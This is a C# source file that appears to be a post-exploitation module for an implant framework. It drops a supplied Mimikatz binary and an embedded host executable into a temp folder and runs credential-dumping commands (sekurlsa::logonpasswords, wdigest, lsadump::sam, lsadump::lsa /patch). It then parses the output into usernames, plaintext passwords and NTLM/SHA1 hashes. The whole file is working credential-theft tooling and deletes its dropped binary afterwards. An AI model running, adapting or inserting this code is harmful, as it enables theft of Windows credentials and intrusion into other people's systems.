using System;
using System.Collections;
using System.Collections.Generic;
using System.Diagnostics;
using System.IO;
using System.Net;
using System.Reflection;
using System.Text;
using System.Threading;

namespace Kx7Qm
{
    /// <summary>Dedicated Mimikatz module: runs the managed WsMimikatz host (MimikatzInProc + powerkatz)
    /// in an isolated .NET child process via WsAsmHost.exe, supplied on demand.</summary>
    public sealed class MimikatzModule
    {
        public object info(IDictionary<string, object> args)
        {
            Dictionary<string, object> o = new Dictionary<string, object>();
            o["success"] = true;
            o["module"] = "mimikatz";
            o["typeName"] = "MimikatzModule";
            o["methods"] = new string[] { "info", "run", "execute", "start", "probe", "logonpasswords", "sam", "lsa", "wdigest", "parse" };
            o["supported"] = IntPtr.Size == 8 && Environment.OSVersion.Platform == PlatformID.Win32NT;
            o["requires"] = "mimikatzBase64 (WsMimikatz.exe) supplied on demand";
            o["assets"] = new string[] { "WsAsmHost.exe" };
            return o;
        }

        public object run(IDictionary<string, object> args) { return Execute(args, false); }
        public object execute(IDictionary<string, object> args) { return Execute(args, false); }
        public object start(IDictionary<string, object> args) { return Execute(args, false); }
        public object probe(IDictionary<string, object> args) { return Execute(args, true); }
        public object parse(IDictionary<string, object> args)
        {
            Dictionary<string, object> o = new Dictionary<string, object>();
            string text = Util.StrArg(args, new string[] { "text", "output", "raw" }, "");
            List<object> creds = (List<object>)ParseCredentials(text);
            o["success"] = true;
            o["credentials"] = creds;
            o["credentialCount"] = creds.Count;
            List<object> hashes = new List<object>();
            for (int i = 0; i < creds.Count; i++)
            {
                Dictionary<string, object> c = creds[i] as Dictionary<string, object>;
                if (c == null) continue;
                bool hasNtlm = c.ContainsKey("ntlm") && Convert.ToString(c["ntlm"]).Length > 0;
                bool hasSha = c.ContainsKey("sha1") && Convert.ToString(c["sha1"]).Length > 0;
                if (!hasNtlm && !hasSha) continue;
                Dictionary<string, object> h = new Dictionary<string, object>();
                if (c.ContainsKey("userName")) h["userName"] = c["userName"];
                if (c.ContainsKey("domain")) h["domain"] = c["domain"];
                if (c.ContainsKey("ntlm")) h["ntlm"] = c["ntlm"];
                if (c.ContainsKey("sha1")) h["sha1"] = c["sha1"];
                hashes.Add(h);
            }
            o["hashes"] = hashes;
            o["hashCount"] = hashes.Count;
            return o;
        }

        public object logonpasswords(IDictionary<string, object> args) { return Execute(WithDefaultCommand(args, "\"privilege::debug\" \"sekurlsa::logonpasswords\""), false); }
        public object wdigest(IDictionary<string, object> args) { return Execute(WithDefaultCommand(args, "\"privilege::debug\" \"sekurlsa::wdigest\""), false); }
        public object lsa(IDictionary<string, object> args) { return Execute(WithDefaultCommand(args, "\"privilege::debug\" \"lsadump::lsa /patch\""), false); }
        public object sam(IDictionary<string, object> args) { return Execute(WithDefaultCommand(args, "\"privilege::debug\" \"lsadump::sam\""), false); }

        private static Dictionary<string, object> WithDefaultCommand(IDictionary<string, object> args, string command)
        {
            Dictionary<string, object> d = new Dictionary<string, object>(StringComparer.OrdinalIgnoreCase);
            foreach (KeyValuePair<string, object> kv in args) d[kv.Key] = kv.Value;
            bool has = false;
            foreach (string k in new string[] { "command", "cmd", "args", "arguments" })
            {
                object v;
                if (d.TryGetValue(k, out v) && v != null && v.ToString().Trim().Length > 0) { has = true; break; }
            }
            if (!has) d["command"] = command;
            return d;
        }

        private static string LineValue(string line)
        {
            int idx = line.LastIndexOf(':');
            if (idx < 0) return "";
            return line.Substring(idx + 1).Trim();
        }

        private static string DetectMimikatzFailure(string text, int exitCode)
        {
            string low = (text ?? "").ToLowerInvariant();
            string[] markers = new string[] {
                "rpc 服务器不可用", "未取得 system 令牌", "没有拿到 system 令牌",
                "cannot perform interception", "seimpersonateprivilege not held",
                "seimpersonateprivilege", "privilege is missing", "a privilege is missing",
                "failed to impersonate", "access denied", "wsasmhost error", "wsasmhost",
                "找不到方法", "exception", "缺少"
            };
            for (int i = 0; i < markers.Length; i++)
            {
                if (low.IndexOf(markers[i], StringComparison.Ordinal) >= 0)
                {
                    if (low.IndexOf("seimpersonateprivilege", StringComparison.Ordinal) >= 0
                        && low.IndexOf("已启用", StringComparison.Ordinal) >= 0)
                        continue;
                    if (markers[i] == "exception" && low.IndexOf("wsasmhost error", StringComparison.Ordinal) < 0
                        && low.IndexOf("system.missing", StringComparison.Ordinal) < 0)
                        continue;
                    string[] lines = (text ?? "").Replace("\r\n", "\n").Replace('\r', '\n').Split('\n');
                    for (int j = 0; j < lines.Length; j++)
                    {
                        string ln = lines[j].Trim();
                        if (ln.Length == 0) continue;
                        if (ln.ToLowerInvariant().IndexOf(markers[i], StringComparison.Ordinal) >= 0)
                            return ln.Length > 400 ? ln.Substring(0, 400) : ln;
                    }
                    return "mimikatz 执行失败";
                }
            }
            return "";
        }

        private static object ParseCredentials(string text)
        {
            List<object> creds = new List<object>();
            if (string.IsNullOrEmpty(text)) return creds;
            string[] lines = text.Replace("\r\n", "\n").Replace('\r', '\n').Split('\n');
            Dictionary<string, object> cur = null;
            string sessionUser = "";
            string sessionDomain = "";
            List<object> seen = new List<object>();
            for (int i = 0; i < lines.Length; i++)
            {
                string raw = lines[i];
                string t = raw.Trim();
                if (t.StartsWith("User Name") && t.IndexOf(':') >= 0 && !t.StartsWith("*"))
                {
                    sessionUser = LineValue(t);
                    continue;
                }
                if (t.StartsWith("Domain") && t.IndexOf(':') >= 0 && !t.StartsWith("*"))
                {
                    sessionDomain = LineValue(t);
                    continue;
                }
                if (!t.StartsWith("*")) continue;
                int c = t.IndexOf(':');
                if (c < 0) continue;
                string key = t.Substring(1, c - 1).Trim().ToLowerInvariant();
                string val = t.Substring(c + 1).Trim();
                if (val.Length == 0) continue;
                if (key == "username")
                {
                    if (cur != null && cur.Count > 0)
                    {
                        AddUnique(creds, seen, cur);
                    }
                    cur = new Dictionary<string, object>();
                    cur["userName"] = val;
                    continue;
                }
                if (cur == null)
                {
                    cur = new Dictionary<string, object>();
                    if (sessionUser.Length > 0) cur["userName"] = sessionUser;
                }
                if (key == "domain") cur["domain"] = val;
                else if (key == "ntlm") cur["ntlm"] = val.ToLowerInvariant();
                else if (key == "sha1") cur["sha1"] = val.ToLowerInvariant();
                else if (key == "lm") cur["lm"] = val.ToLowerInvariant();
                else if (key == "password") cur["password"] = val;
                else if (key == "dpapi") cur["dpapi"] = val;
                else if (key == "credential") cur["credential"] = val;
                else if (cur.Count == 0 && sessionUser.Length > 0) cur["userName"] = sessionUser;
            }
            if (cur != null && cur.Count > 0) AddUnique(creds, seen, cur);
            return creds;
        }

        private static void AddUnique(List<object> creds, List<object> seen, Dictionary<string, object> cur)
        {
            string u = cur.ContainsKey("userName") ? Convert.ToString(cur["userName"]) : "";
            string d = cur.ContainsKey("domain") ? Convert.ToString(cur["domain"]) : "";
            string n = cur.ContainsKey("ntlm") ? Convert.ToString(cur["ntlm"]) : "";
            string p = cur.ContainsKey("password") ? Convert.ToString(cur["password"]) : "";
            string s1 = cur.ContainsKey("sha1") ? Convert.ToString(cur["sha1"]) : "";
            string key = (u + "|" + d + "|" + n + "|" + p + "|" + s1).ToLowerInvariant();
            for (int i = 0; i < seen.Count; i++)
            {
                if (Convert.ToString(seen[i]) == key) return;
            }
            seen.Add(key);
            creds.Add(cur);
        }

        private static string Quote(string s)
        {
            if (s == null) return "\"\"";
            if (s.Length > 0 && s.IndexOfAny(new char[] { ' ', '\t', '"' }) < 0) return s;
            return "\"" + s.Replace("\"", "\\\"") + "\"";
        }

        private static object Execute(IDictionary<string, object> args, bool probe)
        {
            Dictionary<string, object> o = new Dictionary<string, object>();
            try
            {
                string command = Util.StrArg(args, new string[] { "command", "cmd", "args", "arguments" }, "\"privilege::debug\" \"sekurlsa::logonpasswords\"");
                if (probe)
                {
                    Dictionary<string, object> p = new Dictionary<string, object>();
                    p["success"] = true;
                    p["module"] = "mimikatz";
                    p["mode"] = "probe";
                    p["bitness"] = IntPtr.Size * 8;
                    p["user"] = Environment.UserName;
                    p["hasHost"] = Res.Read("WsAsmHost.exe") != null;
                    p["output"] = "bitness=" + (IntPtr.Size * 8) + " user=" + Environment.UserName;
                    return p;
                }
                byte[] asm = PostEx3Util.DecodeB64(args, new string[] { "mimikatzBase64", "assemblyBase64", "mimikatzBytes", "dllBase64" });
                if (asm == null || asm.Length == 0)
                {
                    Dictionary<string, object> err = PostEx3Util.Error("MIMIKATZ_DLL_REQUIRED", "WsMimikatz.exe bytes required via mimikatzBase64");
                    err["module"] = "mimikatz";
                    return err;
                }
                byte[] host = Res.Read("WsAsmHost.exe");
                if (host == null || host.Length == 0) return PostEx3Util.Error("MIMIKATZ_HOST_MISSING", "embedded WsAsmHost.exe not found");
                string dir = Path.Combine(Path.GetTempPath(), "wstmp_asm");
                if (!Directory.Exists(dir)) Directory.CreateDirectory(dir);
                string hostPath = Path.Combine(dir, "WsAsmHost.exe");
                if (!File.Exists(hostPath) || new FileInfo(hostPath).Length != host.Length) File.WriteAllBytes(hostPath, host);
                string asmPath = Path.Combine(dir, "m_" + Guid.NewGuid().ToString("N") + ".exe");
                File.WriteAllBytes(asmPath, asm);
                string channel = Util.StrArg(args, new string[] { "channel" }, "auto");
                string lsaFallback = Util.StrArg(args, new string[] { "lsaFallback", "lsafallback" }, "true");
                string b64Cmd = Convert.ToBase64String(Encoding.UTF8.GetBytes(command));
                string cmdline = Quote(hostPath) + " " + Quote(asmPath) + " " + Quote(b64Cmd) + " " + Quote(channel) + " " + Quote(lsaFallback);
                int timeoutMs = (int)Util.LongArg(args, new string[] { "readWaitTime", "timeout", "waitMs" }, 60000);
                if (timeoutMs <= 0) timeoutMs = 60000;
                if (timeoutMs > 300000) timeoutMs = 300000;
                int exitCode;
                byte[] output;
                string errOut;
                bool ok = TokenCtx.RunCapture(cmdline, dir, timeoutMs, out exitCode, out output, out errOut);
                try { File.Delete(asmPath); } catch (Exception) { }
                if (!ok)
                {
                    Dictionary<string, object> r = PostEx3Util.Error("MIMIKATZ_SPAWN", errOut != null && errOut.Length > 0 ? errOut : "failed to start WsMimikatz host");
                    r["module"] = "mimikatz";
                    return r;
                }
                string text = Util.DecodeAuto(output);
                string failMsg = DetectMimikatzFailure(text, exitCode);
                bool cmdWantsCreds = command.IndexOf("sekurlsa::", StringComparison.OrdinalIgnoreCase) >= 0
                    || command.IndexOf("logonpasswords", StringComparison.OrdinalIgnoreCase) >= 0
                    || command.IndexOf("lsadump::", StringComparison.OrdinalIgnoreCase) >= 0
                    || command.IndexOf("wdigest", StringComparison.OrdinalIgnoreCase) >= 0;
                List<object> creds = (List<object>)ParseCredentials(text);
                if (failMsg.Length == 0 && cmdWantsCreds && creds.Count == 0)
                {
                    failMsg = "未提取到凭据（可能当前权限不足、LSASS 受 PPL 保护或命令输出为空）";
                }
                o["module"] = "mimikatz";
                o["mode"] = "spawn";
                o["excuteFile"] = hostPath;
                o["shellcodeSize"] = asm.Length;
                o["exitCode"] = exitCode;
                o["output"] = text;
                if (output != null) o["outputBase64"] = Convert.ToBase64String(output);
                o["credentials"] = creds;
                o["credentialCount"] = creds.Count;
                List<object> hashes = new List<object>();
                for (int i = 0; i < creds.Count; i++)
                {
                    Dictionary<string, object> c = creds[i] as Dictionary<string, object>;
                    if (c == null) continue;
                    bool hasNtlm = c.ContainsKey("ntlm") && Convert.ToString(c["ntlm"]).Length > 0;
                    bool hasSha = c.ContainsKey("sha1") && Convert.ToString(c["sha1"]).Length > 0;
                    if (!hasNtlm && !hasSha) continue;
                    Dictionary<string, object> h = new Dictionary<string, object>();
                    if (c.ContainsKey("userName")) h["userName"] = c["userName"];
                    if (c.ContainsKey("domain")) h["domain"] = c["domain"];
                    if (c.ContainsKey("ntlm")) h["ntlm"] = c["ntlm"];
                    if (c.ContainsKey("sha1")) h["sha1"] = c["sha1"];
                    hashes.Add(h);
                }
                o["hashes"] = hashes;
                o["hashCount"] = hashes.Count;
                if (failMsg.Length > 0)
                {
                    o["success"] = false;
                    o["error"] = failMsg;
                    o["message"] = failMsg;
                }
                else
                {
                    o["success"] = true;
                    if (exitCode != 0 && text.Trim().Length == 0) o["message"] = "WsMimikatz exited with code " + exitCode;
                }
                return o;
            }
            catch (Exception ex)
            {
                return PostEx3Util.Error("MIMIKATZ_ERROR", PostEx3Util.RootMessage(ex));
            }
        }
    }

    public static class ExtEntry
    {
        public static void Register()
        {
            Runtime.RegisterModule("mimikatz", new MimikatzModule());
        }
    }
}
